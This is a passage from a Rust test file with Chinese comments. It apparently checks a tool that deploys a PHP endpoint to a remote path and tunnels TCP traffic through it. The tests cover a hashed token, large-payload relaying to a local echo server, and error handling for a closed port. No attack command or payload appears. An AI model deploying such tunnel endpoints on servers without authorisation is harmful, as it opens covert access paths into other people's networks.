        // 文件只以 SHA-256 哈希形式包含令牌校验
        let payload = std::fs::read_to_string(&deployed.remote_path).unwrap();
        assert!(!payload.contains(&deployed.token));

        // 连续第二次转发 + 大载荷（跨多帧 / 触发 WINDOW_UPDATE），验证 stop 标志
        // 清理与窗口背压路径。
        let big_target = EchoTarget::start(b"OK:");
        let big_payload = vec![b'z'; 64 * 1024];
        let big_reply = deployed
            .client
            .transact(&big_target.addr(), &big_payload, 8000)
            .expect("大载荷往返");
        assert_eq!(big_reply.len(), 3 + big_payload.len());
        assert_eq!(&big_reply[..3], b"OK:");
        assert_eq!(&big_reply[3..], &big_payload[..]);

        // 目标不可达：PHP 端点返回 RESET，transact 应明确失败而不是挂死。
        let closed_port = free_port();
        let error = deployed
            .client
            .transact(&format!("127.0.0.1:{closed_port}"), b"x", 3000)
            .expect_err("连接被拒绝应报错");
        assert!(
            error.contains("重置") || error.contains("拒绝") || error.contains("超时"),
            "{error}"
        );
        deployed.client.destroy();
    }
}
